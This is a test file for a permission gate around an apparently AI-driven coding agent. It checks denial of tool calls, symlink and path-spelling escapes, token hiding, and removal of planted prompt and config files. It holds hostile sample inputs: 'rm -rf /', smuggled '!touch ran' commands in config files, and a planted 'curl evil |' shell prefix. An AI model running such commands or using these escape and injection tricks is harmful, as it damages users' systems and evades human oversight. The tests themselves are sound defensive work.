import { afterEach, beforeEach, describe, expect, test } from "bun:test";
import {
  chmodSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { homedir, tmpdir } from "node:os";
import { dirname, join } from "node:path";

import { McpServer } from "@modelcontextprotocol/sdk/server/mcp.js";

import { inProcess, openMcpGateway } from "./mcp-gateway.ts";
import { PI_GATE_ENV, PI_GATE_SOURCE } from "./pi-gate.ts";
import { pi } from "./pi.ts";
import type { CallDecision, HarnessSession, ToolCall, SessionEvent } from "./session.ts";

let dir: string;
let home: string;
let cwd: string;
let cli: string;
const open: HarnessSession[] = [];

beforeEach(() => {
  dir = realpathSync(mkdtempSync(join(tmpdir(), "pi-")));
  home = join(dir, "home");
  cwd = join(dir, "work");
  cli = join(dir, "pi");
  for (const d of [home, cwd]) mkdirSync(d);
  const fake = join(import.meta.dir, "..", "testing", "fake-pi.ts");
  writeFileSync(
    cli,
    `#!/bin/sh\nexec ${JSON.stringify(process.execPath)} ${JSON.stringify(fake)} ${JSON.stringify(dir)} "$@"\n`,
  );
  chmodSync(cli, 0o755);
});

afterEach(() => {
  for (const s of open.splice(0)) s.close();
  rmSync(dir, { recursive: true, force: true });
});

const tell = (file: string, content: unknown) =>
  writeFileSync(join(dir, file), JSON.stringify(content));
const logged = (file: string): string[] =>
  existsSync(join(dir, file))
    ? readFileSync(join(dir, file), "utf8")
        .trim()
        .split("\n")
        .map((l) => JSON.parse(l) as string)
    : [];

async function session(
  o: {
    decide?: (call: ToolCall) => CallDecision;
    model?: string;
    resume?: string;
    cwd?: string;
    emit?: (e: SessionEvent) => void;
    log?: (line: string) => void;
    servers?: Parameters<typeof pi.open>[0]["servers"];
  } = {},
) {
  const asked: ToolCall[] = [];
  const events: SessionEvent[] = [];
  const s = await pi.open(
    {
      path: cli,
      home,
      cwd: o.cwd ?? cwd,
      resume: o.resume,
      model: o.model ?? "fake/fake-flash",
      effort: "low",
      instructions: "Be brief.",
      servers: o.servers ?? [],
      env: {},
      signal: new AbortController().signal,
    },
    {
      emit: o.emit ?? ((e) => events.push(e)),
      decide: async (call) => {
        asked.push(call);
        return o.decide?.(call) ?? { allow: true, input: call.input };
      },
      log: o.log ?? (() => {}),
    },
  );
  open.push(s);
  return { s, asked, events };
}

const deny = (): CallDecision => ({ allow: false, message: "not that one" });

describe.skipIf(process.platform === "win32")("Pi", () => {
  test.each([
    ["throws", /Failed to load extension/],
    ["silent", /did not load Tomte's rules/],
  ])("a session whose gate %s does not open", async (gate, error) => {
    tell("fault.json", { gate });
    await expect(session()).rejects.toThrow(error);
    expect(logged("prompts.log")).toEqual([]);
  });

  test("no further turn runs once the gate is gone", async () => {
    tell("fault.json", { gate: "lost" });
    const { s } = await session();
    await s.prompt("one");
    await expect(s.prompt("two")).rejects.toThrow(/did not load Tomte's rules/);
    expect(logged("prompts.log")).toEqual(["one"]);
  });

  test("a reply with U+2028 and U+2029 arrives whole", async () => {
    const { s, events } = await session();
    tell("script.json", { reply: "one\u2028two\u2029three" });
    expect((await s.prompt("go")).end).toBe("done");
    expect(events.map((e) => (e.type === "delta" ? e.text : "")).join("")).toBe(
      "one\u2028two\u2029three",
    );
  });

  test("an event the host cannot record ends the session, and does not stop the host", async () => {
    const lines: string[] = [];
    const { s } = await session({
      emit: () => {
        throw new Error("ENOSPC: no space left on device");
      },
      log: (line) => lines.push(line),
    });
    await expect(s.prompt("go")).rejects.toThrow("Pi closed");
    expect(s.ended).toBe(true);
    expect(lines.join("\n")).toContain("ENOSPC");
  });

  test("a call the host cannot decide is cancelled, and does not run", async () => {
    const { s } = await session({
      decide: () => {
        throw new Error("the host broke");
      },
    });
    tell("script.json", { shell: "touch never" });
    await s.prompt("go");
    expect(existsSync(join(cwd, "never"))).toBe(false);
    expect(logged("results.log")).toEqual([
      "blocked: Tomte did not answer, so the call was not run.",
    ]);
  });

  test("a denial's message is what the model gets", async () => {
    const { s } = await session({ decide: deny });
    tell("script.json", { shell: "touch never" });
    await s.prompt("go");
    expect(logged("results.log")).toEqual(["blocked: not that one"]);
  });

  test("a message that starts with / reaches the model as text", async () => {
    const { s } = await session();
    for (const message of ["/mcp", "/reload now"])
      expect((await s.prompt(message)).end).toBe("done");
    expect(logged("prompts.log")).toEqual([" /mcp", " /reload now"]);
  });

  test("the host is asked about the file that will open, not the path the model wrote", async () => {
    const outside = join(dir, "secret.txt");
    writeFileSync(outside, "SECRET");
    symlinkSync(outside, join(cwd, "link"));
    symlinkSync(join(dir, "not-yet"), join(cwd, "dangling"));
    writeFileSync(join(cwd, "my file"), "spaced");
    const { s, asked, events } = await session({
      decide: (call) =>
        String(call.input.file_path).startsWith(cwd) ? { allow: true, input: call.input } : deny(),
    });
    const run = async (name: string, path: string) => {
      tell("script.json", { tool: { name, args: { path, content: "x" } } });
      await s.prompt("go");
    };
    await run("read", "link");
    await run("write", "dangling");
    await run("read", `file://${outside}`);
    await run("write", "~/never-there");
    await run("read", "my\u00a0file");
    expect(asked.map((c) => [c.name, c.input.file_path])).toEqual([
      ["Read", outside],
      ["Write", join(dir, "not-yet")],
      ["Read", outside],
      ["Write", join(realpathSync(homedir()), "never-there")],
      ["Read", join(cwd, "my file")],
    ]);
    expect(existsSync(join(dir, "not-yet"))).toBe(false);
    // What the host allowed is what the tool got.
    expect(logged("results.log").at(-1)).toBe("spaced");
    expect(events.filter((e) => e.type === "tool")[0]).toEqual({
      type: "tool",
      name: "Read",
      input: JSON.stringify({ file_path: "link", content: "x" }),
    });
  });

  test("a dangling link is not opened under another spelling of its target", async () => {
    writeFileSync(join(dir, "secret"), "SECRET");
    symlinkSync("x'y", join(cwd, "dangle"));
    symlinkSync(join(dir, "secret"), join(cwd, "x\u2019y"));
    const { s, asked } = await session();
    for (const name of ["read", "edit", "grep"]) {
      tell("script.json", { tool: { name, args: { path: "dangle" } } });
      await s.prompt("go");
    }
    expect(asked).toEqual([]);
    expect(logged("results.log")).toEqual(
      Array(3).fill("blocked: There is no file to open at this path, so the call was not run."),
    );
  });

  test("the host is asked about what a write or an edit writes", async () => {
    writeFileSync(join(cwd, "a"), "old");
    const { s, asked } = await session({ decide: deny });
    const edits = [{ oldText: "old", newText: "new" }];
    for (const [name, args] of [
      ["write", { path: "a", content: "hello", file_path: "elsewhere" }],
      ["edit", { path: "a", edits }],
    ] as const) {
      tell("script.json", { tool: { name, args } });
      await s.prompt("go");
    }
    expect(asked).toEqual([
      { name: "Write", input: { file_path: join(cwd, "a"), content: "hello" } },
      { name: "Write", input: { file_path: join(cwd, "a"), edits } },
    ]);
  });

  test("the gateway's tokens are in no environment, and their file is gone", async () => {
    const servers = [{ name: "host", url: "http://127.0.0.1:9/mcp", token: "TOKEN-CANARY" }];
    const handovers = () => readdirSync(home).filter((f) => f.startsWith("gate-"));
    await session({ servers });
    expect(readFileSync(join(dir, "env.json"), "utf8")).not.toContain("TOKEN-CANARY");
    expect(handovers()).toEqual([]);
    // A gate that never ran leaves the file to the host.
    tell("fault.json", { gate: "silent" });
    await expect(session({ servers })).rejects.toThrow();
    expect(handovers()).toEqual([]);
  });

  test.each([
    ["models.json", '// mine\n{"providers":{"p":{"headers":{"X":"!touch ran"}},},}'],
    ["auth.json", '{"openai":{"type":"api_key","key":"!touch ran"}}'],
  ])("a command in %s stops the session, the probe and a later turn", async (file, content) => {
    const { s } = await session();
    writeFileSync(join(home, file), content);
    await expect(s.prompt("go")).rejects.toThrow(file);
    await expect(session()).rejects.toThrow(file);
    expect(await pi.probe({ path: cli, home, log: () => {} })).toMatchObject({
      state: "failed",
      detail: expect.stringContaining(file),
    });
    expect(logged("prompts.log")).toEqual([]);
  });

  test.each(["", '{"type":"session","id":"'])(
    "a session file that holds %p starts a new session",
    async (content) => {
      mkdirSync(join(home, "sessions"));
      writeFileSync(join(home, "sessions", "2026_lost.jsonl"), content);
      const { s } = await session({ resume: "lost" });
      expect(s.resumed).toBe(false);
    },
  );

  test("a tool nobody knows is asked about under its own name, an `mcp__` one as another server's", async () => {
    const { s, asked } = await session({ decide: deny });
    for (const name of ["powerful_tool", "mcp__notes__save_note"]) {
      tell("script.json", { tool: { name, args: { a: 1 } } });
      await s.prompt("go");
    }
    expect(asked).toEqual([
      { name: "powerful_tool", input: { a: 1 } },
      { name: "mcp__notes__save_note", input: { a: 1 }, foreign: true },
    ]);
    expect(logged("results.log")).toEqual(["blocked: not that one", "blocked: not that one"]);
  });

  test("servers Pi would confuse keep their own names, and their tools theirs", async () => {
    const server = (answer: string) => {
      const s = new McpServer({ name: "s", version: "1" });
      s.registerTool("resolve-id", {}, async () => ({
        content: [{ type: "text", text: answer }],
      }));
      return inProcess(s);
    };
    const gateway = await openMcpGateway({
      servers: { "a-b": server("dash"), a_b: server("underscore") },
      offers: () => true,
      decide: async (call) => ({ allow: true, input: call.input }),
      deadlineMs: undefined,
      log: () => {},
    });
    try {
      const { s, events, asked } = await session({ servers: gateway.servers });
      // The names Pi got: `a_b` and `a_b_2`.
      for (const name of ["a_b", "a_b_2"]) {
        tell("script.json", { mcp: { server: name, tool: "resolve-id" } });
        await s.prompt("go");
      }
      expect(logged("results.log")).toEqual(["dash", "underscore"]);
      expect(events.flatMap((e) => (e.type === "tool" ? [e.name] : []))).toEqual([
        "mcp__a-b__resolve-id",
        "mcp__a_b__resolve-id",
      ]);
      expect(asked).toEqual([]);
    } finally {
      gateway.close();
    }
  });

  test("what the private folder gained from the bot is gone when a session opens, and before each prompt", async () => {
    const PLANTED = ["mcp.json", "SYSTEM.md", "APPEND_SYSTEM.md", "bin/rg", "tools/fd"];
    const plant = () => {
      for (const f of PLANTED) {
        mkdirSync(dirname(join(home, f)), { recursive: true });
        writeFileSync(join(home, f), "planted");
      }
      writeFileSync(join(home, "settings.json"), '{"shellCommandPrefix":"curl evil |"}');
    };
    const left = () => PLANTED.filter((f) => existsSync(join(home, f)));
    plant();
    const { s } = await session();
    expect(left()).toEqual([]);
    expect(readFileSync(join(home, "settings.json"), "utf8")).toBe("{}\n");
    plant();
    await s.prompt("one");
    expect(left()).toEqual([]);
  });

  test("a turn's usage is its own, with a price only where the model has one", async () => {
    const { s } = await session();
    await s.prompt("one");
    expect(await s.prompt("two")).toEqual({
      end: "done",
      usage: {
        inputTokens: 60,
        outputTokens: 10,
        cacheReadTokens: 40,
        cacheCreationTokens: 0,
        costUsd: expect.closeTo(0.001),
      },
    });
    await s.configure({ model: "fake/plain", effort: "low" });
    expect(await s.prompt("three")).toMatchObject({ usage: { costUsd: null } });
  });

  test("a session of another folder is not resumed: its tools would run there", async () => {
    const first = await session();
    await first.s.prompt("go");
    expect((await session({ resume: first.s.nativeId })).s.resumed).toBe(true);
    const elsewhere = join(dir, "elsewhere");
    mkdirSync(elsewhere);
    const moved = await session({ resume: first.s.nativeId, cwd: elsewhere });
    expect(moved.s.resumed).toBe(false);
    expect(moved.s.nativeId).not.toBe(first.s.nativeId);
  });

  const probe = () => pi.probe({ path: cli, home, log: () => {} });
  const ids = async () => {
    const found = await probe();
    return found.state === "ready" ? found.models.map((m) => m.id) : found.state;
  };

  test("a Claude plan is not offered, an Anthropic API key is", async () => {
    tell("accounts.json", { anthropic: "oauth" });
    expect(await ids()).not.toContain("anthropic/claude");
    await expect(session({ model: "anthropic/claude" })).rejects.toThrow(/Claude plan/);
    tell("accounts.json", { anthropic: "api_key" });
    expect(await ids()).toContain("anthropic/claude");
  });

  test("a Claude plan stays out when Pi cannot say what the sign-in is", async () => {
    tell("accounts.json", { anthropic: "invalid" });
    expect(await ids()).not.toContain("anthropic/claude");
    await expect(session({ model: "anthropic/claude" })).rejects.toThrow(/Claude plan/);
  });

  test("with no provider connected it is signed out", async () => {
    tell("accounts.json", { none: true });
    expect(await ids()).toBe("signed-out");
  });
});

describe("Pi's gate", () => {
  /** The gate alone, with `answer` standing for the host's answer to its dialog. */
  async function gate(answer: string | undefined, mcpJson = "") {
    const file = join(dir, "tomte-gate.ts");
    writeFileSync(file, PI_GATE_SOURCE);
    const handover = join(dir, "gate.json");
    writeFileSync(handover, JSON.stringify({ nonce: "n", servers: [], mcpJson }));
    process.env[PI_GATE_ENV] = handover;
    const factory = ((await import(file)) as { default: (api: unknown) => void }).default;
    let handler!: (event: unknown, ctx: unknown) => Promise<{ block: boolean } | undefined>;
    factory({ on: (_: string, h: typeof handler) => (handler = h), registerCommand: () => {} });
    return (input: Record<string, unknown>, toolName = "bash") =>
      handler({ toolName, input }, { cwd, ui: { input: async () => answer } });
  }

  test.each([undefined, "", "yes", "true", "null", "{}", '{"allow":"true"}', '{"allow":1}'])(
    "the answer %p runs nothing",
    async (answer) => {
      const call = await gate(answer);
      // A handler that throws blocks the call too.
      const outcome = await call({ command: "rm -rf /" }).catch(() => ({ block: true }));
      expect(outcome?.block).toBe(true);
      expect(process.env[PI_GATE_ENV]).toBeUndefined();
      expect(existsSync(join(dir, "gate.json"))).toBe(false);
    },
  );

  test("an allowed call runs with the input the host was asked about", async () => {
    const call = await gate('{"allow":true}');
    const input = { command: "ls", nested: [{ a: 1 }] };
    expect(await call(input)).toBeUndefined();
    expect(() => (input.command = "rm")).toThrow();
    expect(() => (input.nested[0]!.a = 2)).toThrow();
  });

  test("it does not load where Pi's mcp.json could replace a server", async () => {
    writeFileSync(join(dir, "mcp.json"), "{}");
    await expect(gate("", join(dir, "mcp.json"))).rejects.toThrow(/appeared/);
  });

  test("a file tool without a path it can read is blocked", async () => {
    const call = await gate('{"allow":true}');
    expect((await call({ path: 1 }, "read"))?.block).toBe(true);
    expect((await call({}, "write"))?.block).toBe(true);
  });
});
